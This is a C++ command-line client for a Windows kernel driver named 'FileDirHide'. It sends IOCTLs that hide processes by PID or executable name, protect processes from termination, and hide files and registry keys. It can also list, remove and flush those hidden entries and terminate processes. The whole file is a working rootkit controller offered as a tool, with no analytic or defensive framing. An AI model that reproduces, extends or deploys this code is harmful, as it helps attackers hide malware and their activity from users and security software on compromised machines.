#include <Windows.h>
#include <TlHelp32.h>
#include <cstdio>
#include <cwchar>

#define IOCTL_LIST_FILES            CTL_CODE(0x8000, 0x0E00, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REGISTER_FILE         CTL_CODE(0x8000, 0x0E01, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_FLUSH_FILES           CTL_CODE(0x8000, 0x0E02, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REMOVE_FILE           CTL_CODE(0x8000, 0x0E03, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_PROCESS          CTL_CODE(0x8000, 0x0E10, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_PROTECT_PROCESS       CTL_CODE(0x8000, 0x0E11, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_LIST_PROCESS_ENTRIES  CTL_CODE(0x8000, 0x0E12, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REMOVE_PROCESS_ENTRY  CTL_CODE(0x8000, 0x0E13, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_REGISTRY         CTL_CODE(0x8000, 0x0E20, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_REMOVE_REGISTRY_ENTRY CTL_CODE(0x8000, 0x0E21, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_LIST_REGISTRY_ENTRIES CTL_CODE(0x8000, 0x0E22, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_DUMP_REGISTRY_STATS   CTL_CODE(0x8000, 0x0E23, METHOD_BUFFERED, FILE_ANY_ACCESS)

struct ENTRY_OUTPUT
{
	ULONG Count;
	ULONG Pids[32];
	UCHAR Flags[32];
};

struct REGISTER_INPUT
{
	ULONG PathBytesLength;
	WCHAR Path[512];
};

struct REGISTRY_LIST_OUTPUT
{
	ULONG Count;
	ULONG Indexes[32];
	USHORT Lengths[32];
	WCHAR Paths[32][520];
};

static DWORD FindByName(const wchar_t* Name)
{
	HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	PROCESSENTRY32W entry{};
	DWORD found = 0;

	if (snap == INVALID_HANDLE_VALUE)
		return 0;

	entry.dwSize = sizeof(entry);

	if (Process32FirstW(snap, &entry))
	{
		do
		{
			if (_wcsicmp(entry.szExeFile, Name) == 0)
			{
				found = entry.th32ProcessID;
				break;
			}
		} while (Process32NextW(snap, &entry));
	}

	CloseHandle(snap);
	return found;
}

int wmain(int argc, wchar_t** argv)
{
	HANDLE device;
	DWORD code = 0;
	ULONG value = 0;
	DWORD returned = 0;
	ULONG fileMode = 0;
	const wchar_t* path = nullptr;
	ENTRY_OUTPUT output{};
	ULONG regMode = 0;
	REGISTRY_LIST_OUTPUT regOutput{};

	if (argc < 2)
	{
		wprintf(L"Usage: prc.exe [-fp path | -fl | -fr idx | -fa | -hp pid | -pp pid | -rp idx | -lp | -n name | -k pid | -kp path | -kx idx | -kl]\n");
		return 1;
	}

	if (_wcsicmp(argv[1], L"-hp") == 0 && argc > 2) { code = IOCTL_HIDE_PROCESS; value = wcstoul(argv[2], nullptr, 10); }
	else if (_wcsicmp(argv[1], L"-pp") == 0 && argc > 2) { code = IOCTL_PROTECT_PROCESS; value = wcstoul(argv[2], nullptr, 10); }
	else if (_wcsicmp(argv[1], L"-rp") == 0 && argc > 2) { code = IOCTL_REMOVE_PROCESS_ENTRY; value = wcstoul(argv[2], nullptr, 10); }
	else if (_wcsicmp(argv[1], L"-lp") == 0) { code = IOCTL_LIST_PROCESS_ENTRIES; }
	else if (_wcsicmp(argv[1], L"-fp") == 0 && argc > 2) { fileMode = 1; path = argv[2]; }
	else if (_wcsicmp(argv[1], L"-fr") == 0 && argc > 2) { fileMode = 2; value = wcstoul(argv[2], nullptr, 10); }
	else if (_wcsicmp(argv[1], L"-fa") == 0) { fileMode = 3; }
	else if (_wcsicmp(argv[1], L"-kp") == 0 && argc > 2) { regMode = 1; path = argv[2]; }
	else if (_wcsicmp(argv[1], L"-kx") == 0 && argc > 2) { regMode = 2; value = wcstoul(argv[2], nullptr, 10); }
	else if (_wcsicmp(argv[1], L"-kl") == 0) { regMode = 3; }
	else if (_wcsicmp(argv[1], L"-kd") == 0) { regMode = 4; }
	else if (_wcsicmp(argv[1], L"-n") == 0 && argc > 2)
	{
		value = FindByName(argv[2]);

		if (value == 0)
		{
			wprintf(L"[!] No process named %s\n", argv[2]);
			return 2;
		}

		code = IOCTL_HIDE_PROCESS;
	}
	else if (_wcsicmp(argv[1], L"-k") == 0 && argc > 2)
	{
		DWORD pid = wcstoul(argv[2], nullptr, 10);
		HANDLE target = OpenProcess(PROCESS_TERMINATE, FALSE, pid);

		if (target == nullptr)
		{
			wprintf(L"[!] OpenProcess failed (%lu)\n", GetLastError());
			return 5;
		}

		if (!TerminateProcess(target, 0))
		{
			wprintf(L"[!] TerminateProcess failed (%lu)\n", GetLastError());
			CloseHandle(target);
			return 6;
		}

		CloseHandle(target);
		wprintf(L"[+] Terminated %lu\n", pid);
		return 0;
	}
	else
	{
		wprintf(L"[!] Bad arguments\n");
		return 1;
	}

	device = CreateFileW(L"\\\\.\\FileDirHide", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);

	if (device == INVALID_HANDLE_VALUE)
	{
		wprintf(L"[!] Cannot open device (error %lu)\n", GetLastError());
		return 3;
	}

	if (fileMode != 0)
	{
		if (fileMode == 1)
		{
			REGISTER_INPUT input{};
			ULONG index = 0;

			input.PathBytesLength = (ULONG)(wcslen(path) * sizeof(WCHAR));
			wcsncpy_s(input.Path, path, _TRUNCATE);

			if (!DeviceIoControl(device, IOCTL_REGISTER_FILE, &input, sizeof(input), &index, sizeof(index), &returned, nullptr))
			{
				wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
				CloseHandle(device);
				return 4;
			}

			wprintf(L"[+] Index %lu\n", index);
			CloseHandle(device);
			return 0;
		}

		DWORD fileCode = (fileMode == 2) ? IOCTL_REMOVE_FILE : IOCTL_FLUSH_FILES;

		if (!DeviceIoControl(device, fileCode, &value, sizeof(value), &output, sizeof(output), &returned, nullptr))
		{
			wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
			CloseHandle(device);
			return 4;
		}

		wprintf(L"[+] Done\n");
		CloseHandle(device);
		return 0;
	}

	if (regMode != 0)
	{
		if (regMode == 1)
		{
			REGISTER_INPUT input{};
			ULONG index = 0;

			input.PathBytesLength = (ULONG)(wcslen(path) * sizeof(WCHAR));
			wcsncpy_s(input.Path, path, _TRUNCATE);

			if (!DeviceIoControl(device, IOCTL_HIDE_REGISTRY, &input, sizeof(input), &index, sizeof(index), &returned, nullptr))
			{
				wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
				CloseHandle(device);
				return 4;
			}

			wprintf(L"[+] Index %lu\n", index);
			CloseHandle(device);
			return 0;
		}

		if (regMode == 2)
		{
			if (!DeviceIoControl(device, IOCTL_REMOVE_REGISTRY_ENTRY, &value, sizeof(value), &output, sizeof(output), &returned, nullptr))
			{
				wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
				CloseHandle(device);
				return 4;
			}

			wprintf(L"[+] Removed %lu\n", value);
			CloseHandle(device);
			return 0;
		}

		if (regMode == 4)
		{
			ULONG stats[8]{};

			if (!DeviceIoControl(device, IOCTL_DUMP_REGISTRY_STATS, nullptr, 0, stats, sizeof(stats), &returned, nullptr))
			{
				wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
				CloseHandle(device);
				return 4;
			}

			wprintf(L"enum=%lu irql=%lu idfail=%lu objnull=%lu match=%lu bump=%lu last=%lu cnt=%lu\n",
				stats[0], stats[1], stats[2], stats[3], stats[4], stats[5], stats[6], stats[7]);
			CloseHandle(device);
			return 0;
		}

		if (!DeviceIoControl(device, IOCTL_LIST_REGISTRY_ENTRIES, nullptr, 0, &regOutput, sizeof(regOutput), &returned, nullptr))
		{
			wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
			CloseHandle(device);
			return 4;
		}

		wprintf(L"Idx  Path\n");

		for (ULONG i = 0; i < regOutput.Count; i++)
		{
			regOutput.Paths[i][regOutput.Lengths[i] / sizeof(WCHAR)] = 0;
			wprintf(L"%3lu  %s\n", regOutput.Indexes[i], regOutput.Paths[i]);
		}

		CloseHandle(device);
		return 0;
	}

	if (!DeviceIoControl(device, code, &value, sizeof(value), &output, sizeof(output), &returned, nullptr))
	{
		wprintf(L"[!] IOCTL failed (%lu)\n", GetLastError());
		CloseHandle(device);
		return 4;
	}

	if (code == IOCTL_LIST_PROCESS_ENTRIES)
	{
		wprintf(L"Idx  PID    Flags\n");

		for (ULONG i = 0; i < output.Count; i++)
			wprintf(L"%3lu  %-6lu %s%s\n", i, output.Pids[i],
				(output.Flags[i] & 1) ? L"hidden " : L"",
				(output.Flags[i] & 2) ? L"protected" : L"");
	}
	else
	{
		wprintf(L"[+] Done\n");
	}

	CloseHandle(device);
	return 0;
}
